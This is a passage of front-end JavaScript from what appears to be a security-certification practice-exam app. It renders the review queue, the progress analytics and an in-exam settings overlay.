    return`<div class="review-row">
    <div class="idx" style="color:${a.score>=70?'var(--success)':a.score>=50?'var(--warning)':'var(--danger)'}">${a.score}</div>
    <div class="t">${esc(label)}
    <div class="m"><span class="mini-tag">${a.correct}/${a.total} correct</span><span class="mini-tag">${Math.floor(a.dur/60)}m ${a.dur%60}s</span><span class="mini-tag">${date}</span></div></div>
  </div>`;}).join('')}</div>`;
}
function reviewRowHtml(id,idxObj){
  const q=idxObj[id];if(!q)return'';
  const stats=_loadJson(STATS_KEY,{})[id]||{};
  const isP=q.type.indexOf('pbq')===0;
  return`<div class="review-row"><div class="idx">${isP?'P':'M'}</div>
  <div class="t">${esc(String(q.stem||q.title||q.scenario||'').slice(0,150))}${String(q.stem||q.title||q.scenario||'').length>150?'…':''}
    <div class="m"><span class="mini-tag ${isP?'pbq':''}">${isP?'PBQ '+q.type.replace('pbq-',''):'MCQ '+q.type.replace('mcq-','')}</span>
    <span class="mini-tag">DO ${q.domain}</span>
    ${stats.a?`<span class="mini-tag ${stats.last?'':'bad'}">${stats.last?'Recovered':'Missed'} · ${stats.a}×</span>`:''}</div></div>
  <button class="chip" data-on-click="retestIds(['${id}'])">Retest</button></div>`;
}
function renderReview(){
  const idx=_qIndex();
  const last=missedLastTime(), ever=everMissed();
  $('review-root').innerHTML=`
  <div class="tab-head"><div class="tab-eyebrow">Review</div><h1 class="tab-title" tabindex="-1">Review Queue</h1>
  <div class="tab-sub">Questions you missed, ordered by most recent session. Retest one or all.</div></div>
  ${last.length?`<div class="panel"><h3>Missed last session · ${last.length}</h3>
    <div style="margin-bottom:12px"><button class="chip selected" data-on-click="retestIds(missedLastTime())">Retest ${Math.min(last.length,25)} questions</button></div>
    <div class="row-list">${last.slice(0,25).map(id=>reviewRowHtml(id,idx)).join('')}</div></div>`:''}
  ${ever.length?`<div class="panel"><h3>Previously missed · ${ever.length}</h3>
    <div style="margin-bottom:12px"><button class="chip selected" data-on-click="retestIds(everMissed())">Retest up to 25</button></div>
    <div class="row-list">${ever.slice(0,25).map(id=>reviewRowHtml(id,idx)).join('')}</div></div>`
    :(!last.length?`<div class="panel"><h3>No misses recorded</h3><div style="color:var(--text-dim);font-size:12px">Complete a session; incorrect answers are added here automatically.</div></div>`:'')}`;
}

const DOMAIN_NAMES={'1.0':'General Security Concepts','2.0':'Threats, Vulnerabilities and Mitigations','3.0':'Security Architecture','4.0':'Security Operations','5.0':'Security Program Management'};
function _dayKey(ts){const d=new Date(ts);return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0');}
function activityCells(attempts){
  const byDay={};attempts.forEach(a=>{const k=_dayKey(a.at);byDay[k]=(byDay[k]||0)+1;});
  const today=new Date();today.setHours(0,0,0,0);
  const start=new Date(today);start.setDate(start.getDate()-83);start.setDate(start.getDate()-start.getDay());
  const cells=[],d=new Date(start);
  while(d<=today){const k=_dayKey(d.getTime());cells.push({k,n:byDay[k]||0,label:d.toLocaleDateString()});d.setDate(d.getDate()+1);}
  return cells;
}
function objectiveMapHtml(){
  const by=objectiveStats(60);
  const doms=['1.0','2.0','3.0','4.0','5.0'];
  const cell=o=>{const r=by[o];const acc=r&&r.n?r.ok/r.n:null;
    const lvl=acc===null?'none':acc>=0.85?'hi':acc>=0.7?'ok':acc>=0.55?'mid':'lo';
    return `<button class="om-cell om-${lvl}" data-obj="${o}" title="${esc(o+' '+OBJ701[o])}${r?` · ${r.ok}/${r.n} correct`:' · not seen yet'}" aria-label="Objective ${o}: ${acc===null?'not seen yet':Math.round(acc*100)+' percent'}"><span>${o}</span><b>${acc===null?'·':Math.round(acc*100)}</b></button>`;};
  return `<div class="panel"><h3>Objectives</h3>
    <p class="panel-note">Accuracy per exam objective over your last 60 sessions. Hover or tap for the title.</p>
    <div class="om">${doms.map(d=>`<div class="om-row"><span class="om-d" title="${esc(DOMAIN_NAMES[d])}">${d.replace('.0','')}</span>
      <div class="om-cells">${Object.keys(OBJ701).filter(o=>o[0]===d[0]).map(cell).join('')}</div></div>`).join('')}</div>
    <div class="om-legend"><span><i class="om-sw om-hi"></i>85%+</span><span><i class="om-sw om-ok"></i>70–84</span><span><i class="om-sw om-mid"></i>55–69</span><span><i class="om-sw om-lo"></i>under 55</span><span><i class="om-sw om-none"></i>not seen</span></div>
  </div>`;
}
function pacingHtml(attempts){
  const forms=attempts.filter(a=>a.mode==='exam'&&a.total===90).slice(-5);
  if(!forms.length)return '';
  let mc=0,mn=0,pc=0,pn=0;
  forms.forEach(a=>a.items.forEach(it=>{ if(!it.sec)return; if(String(it.type).startsWith('pbq')){pc+=it.sec;pn++;}else{mc+=it.sec;mn++;} }));
  const used=Math.round(forms.reduce((t,a)=>t+(a.dur||0),0)/forms.length);
  const m=mn?Math.round(mc/mn):0, pq=pn?Math.round(pc/pn):0;
  return `<div class="panel"><h3>Pacing · last ${forms.length} full form${forms.length===1?'':'s'}</h3>
    <dl class="pace">
      <div><dt>Per MCQ</dt><dd>${m}s</dd><small>${m>60?'over the 60s budget':'inside the 60s budget'}</small></div>
      <div><dt>Per PBQ</dt><dd>${fmtClock(pq)}</dd><small>${pq>360?'heavy; consider skipping and returning':'workable'}</small></div>
      <div><dt>Time used</dt><dd>${fmtClock(used)}</dd><small>of 90:00 on average</small></div>
    </dl></div>`;
}
function renderAnalytics(){
  const attempts=_loadJson(ATTEMPTS_KEY,[]);
  const exams=attempts.filter(a=>a.mode==='exam'&&a.total===90);
  const last15=attempts.slice(-15);
  const last10=attempts.slice(-10);
  const avg10=last10.length?Math.round(last10.reduce((s,a)=>s+a.score,0)/last10.length):0;
  const passRate=exams.length?Math.round(exams.filter(a=>calcScaledScore(a.score)>=750).length/exams.length*100):null;
  const totalQ=attempts.reduce((s,a)=>s+(a.total||0),0);
  const timeSec=attempts.reduce((s,a)=>s+(a.dur||0),0);
  const agg={};
  attempts.forEach(a=>(a.items||[]).forEach(it=>{const g=agg[it.d]||(agg[it.d]={n:0,ok:0});g.n++;if(it.ok)g.ok++;}));
  const domains=Object.entries(agg).map(([d,g])=>({d,acc:Math.round(g.ok/g.n*100),n:g.n})).sort((a,b)=>a.d.localeCompare(b.d));
  $('analytics-root').innerHTML=`
  <div class="tab-head"><div class="tab-eyebrow">Analytics</div><h1 class="tab-title" tabindex="-1">Progress</h1>
  <div class="tab-sub">Score history, accuracy per exam objective and pacing, from your recorded sessions.</div></div>
  <div class="stat-row">
    <div class="stat-card"><div class="k">Sessions</div><div class="v">${attempts.length}</div><div class="s">${exams.length} full-length · ${attempts.length-exams.length} drills</div></div>
    <div class="stat-card"><div class="k">Average · last 10</div><div class="v">${attempts.length?avg10+'%':'—'}</div><div class="s">all modes</div></div>
    <div class="stat-card"><div class="k">Full-exam pass rate</div><div class="v">${passRate===null?'—':passRate+'%'}</div><div class="s">750 / 900 or above</div></div>
    <div class="stat-card"><div class="k">Time on task</div><div class="v">${Math.round(timeSec/60)}<span style="font-size:12px;color:var(--text-dim)"> min</span></div><div class="s">${totalQ} questions answered</div></div>
  </div>
  <div class="panel"><h3>Score trend</h3>${last15.length?`
    <div class="trend">${last15.map(a=>`<div class="trend-col" title="${esc(a.label||a.mode)} · ${a.score}% · ${new Date(a.at).toLocaleDateString()}"><div class="trend-bar" style="height:${Math.max(4,a.score)}%"></div><div class="trend-lbl">${a.score}</div></div>`).join('')}</div>
    <div class="trend-meta"><span>${new Date(last15[0].at).toLocaleDateString(undefined,{month:'short',day:'numeric'})}</span><span>${new Date(last15[last15.length-1].at).toLocaleDateString(undefined,{month:'short',day:'numeric'})}</span></div>`
    :'<div style="color:var(--text-dim);font-size:12px">No sessions recorded yet.</div>'}</div>
  ${objectiveMapHtml()}
  ${pacingHtml(attempts)}
  <div class="panel"><h3>Recent attempts</h3>${attemptRowsHtml(8)}</div>`;
}

// ---------- IN-EXAM SETTINGS LAYER (phone-stack forward/back) ----------
function openSettingsLayer(){
  const reviewing=!!S.reviewMode&&$('exam-screen').classList.contains('active');
  const live=S.questions.length&&!S.endTime&&$('exam-screen').classList.contains('active')&&!reviewing;
  if(live&&typeof pauseExam==='function')pauseExam();
  $('settings-layer-root').innerHTML=settingsBoardMarkup(
    reviewing?'Post-Exam Review':'Mid-Exam',
    reviewing
      ?'Review mode is read-only. Answers are locked and the timer is stopped. Press Back to return to the review grid.'
      :'Exam is paused while Settings is open. Press Back to resume exactly where you left off.');
  $('settings-layer').classList.add('open');
}
function closeSettingsLayer(){
  $('settings-layer').classList.remove('open');
  if(!S.reviewMode&&S.pauseStart!==null&&$('exam-screen').classList.contains('active')&&typeof resumeExam==='function')resumeExam();
}

if(cloudCfg())setCloudState('configured','Saved credentials. Run Sync now to pull remote attempts.');
route();
if(cloudCfg())setTimeout(()=>{cloudSyncNow();},400);
